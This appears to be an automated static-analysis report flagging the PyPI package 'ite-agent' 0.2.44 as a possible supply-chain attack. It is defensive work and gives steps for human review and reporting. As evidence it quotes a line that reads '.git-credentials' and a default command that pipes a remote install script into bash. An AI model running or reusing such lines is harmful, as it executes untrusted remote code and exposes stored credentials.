# Suspicious package report: `ite-agent` 0.2.44 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `ite-agent` |
| Version | `0.2.44` |
| Ecosystem | pypi |
| Risk score | 79 / 100 (high) |
| Published | 2026-12-18T16:09:25Z |
| Scanned | 2026-12-19T22:58:19Z |
| Registry page | https://pypi.org/project/ite-agent/0.2.44/ |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `ite/remote/github.py`:

  ```text
  path = home / ".git-credentials"
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `ite/update_check.py`:

  ```text
  installer = str(payload.get("installerCommand") or "curl -fsSL https://ite.kiishi.live/install.sh | bash").strip()
  ```

- **sparse-metadata** (info, +4): Missing or placeholder repository URL.

## Suggested text for an upstream report

The pypi package `ite-agent` version `0.2.44` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.
- Missing or placeholder repository URL.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fite-agent%400.2.44&package=pypi%2Fite-agent%400.2.44
